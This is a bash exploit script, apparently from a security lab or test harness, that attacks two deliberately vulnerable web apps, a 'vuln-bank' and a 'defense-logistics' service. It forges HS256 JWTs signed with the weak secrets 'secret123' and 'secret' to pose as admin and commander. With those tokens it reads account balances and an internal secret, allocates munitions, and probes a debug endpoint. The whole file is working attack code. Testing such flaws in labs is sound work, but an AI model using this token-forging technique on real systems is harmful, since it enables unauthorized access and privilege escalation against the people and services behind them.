#!/usr/bin/env bash
# JWT-WeakKey — vuln-bank (secret123) + defense-logistics (secret)
TARGET=${1:-192.0.2.141}

echo "[JWT-WeakKey] === vuln-bank: HS256 weak secret 'secret123' ==="
BANK_PORT=8083
TOKEN=$(curl -s -X POST "http://$TARGET:$BANK_PORT/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)

echo "[JWT-WeakKey] Forging admin token with weak secret..."
FORGED_BANK=$(python3 -c "
import base64, hmac, hashlib, json
def b64url(d):
    return base64.urlsafe_b64encode(d if isinstance(d,bytes) else d.encode()).decode().rstrip('=')
header  = b64url(json.dumps({'alg':'HS256','typ':'JWT'}))
payload = b64url(json.dumps({'user_id':1,'username':'admin','is_admin':True,'role':'admin'}))
sig     = hmac.new(b'secret123', f'{header}.{payload}'.encode(), hashlib.sha256).digest()
print(f'{header}.{payload}.{b64url(sig)}')
" 2>/dev/null)

# Use forged token to hit privileged endpoints
for acc in ACC000001 ACC000002 ACC000003 ACC000004 ACC000005; do
  curl -s -o /dev/null -w "[JWT-bank] /check_balance/$acc → %{http_code}\n" --max-time 5 \
    -H "Authorization: Bearer $FORGED_BANK" \
    "http://$TARGET:$BANK_PORT/check_balance/$acc"
done
curl -s --max-time 5 -H "Authorization: Bearer $FORGED_BANK" \
  "http://$TARGET:$BANK_PORT/internal/secret" | head -c 200
echo ""

echo "[JWT-WeakKey] === defense-logistics: HS256 weak secret 'secret' ==="
LOG_PORT=8000
TOKEN_LOG=$(curl -s -X POST "http://$TARGET:$LOG_PORT/api/v1/auth" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=logistics_officer&password=log_pass_123" | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('access_token',''))" 2>/dev/null)

FORGED_LOG=$(python3 -c "
import base64, hmac, hashlib, json
def b64url(d):
    return base64.urlsafe_b64encode(d if isinstance(d,bytes) else d.encode()).decode().rstrip('=')
header  = b64url(json.dumps({'alg':'HS256','typ':'JWT'}))
payload = b64url(json.dumps({'sub':'attacker','role':'commander','is_admin':True}))
sig     = hmac.new(b'secret', f'{header}.{payload}'.encode(), hashlib.sha256).digest()
print(f'{header}.{payload}.{b64url(sig)}')
" 2>/dev/null)

curl -s -o /dev/null -w "[JWT-logistics] forged commander → %{http_code}\n" --max-time 5 \
  -X POST "http://$TARGET:$LOG_PORT/api/v1/allocate" \
  -H "Authorization: Bearer $FORGED_LOG" \
  -H "Content-Type: application/json" \
  -d '{"item_type":"munitions","amount":1000}'

curl -s -o /dev/null -w "[JWT-logistics] debug/inventory → %{http_code}\n" --max-time 5 \
  "http://$TARGET:$LOG_PORT/api/v1/debug/inventory"

echo "[JWT-WeakKey] Complete"
